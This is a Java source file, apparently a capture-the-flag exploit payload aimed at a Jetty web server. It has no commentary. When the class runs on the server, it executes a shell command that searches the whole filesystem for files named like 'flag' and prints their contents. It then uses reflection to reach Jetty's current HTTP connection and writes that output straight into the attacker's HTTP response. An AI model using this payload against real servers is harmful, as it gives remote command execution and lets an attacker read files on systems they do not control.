import java.nio.file.*;

public class Cat {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "find / -type f -iname '*flag*' -exec grep -H flag {} \\; 2>/dev/null"});
    echo(new String(p.getInputStream().readAllBytes(), "UTF-8"));
  }
}
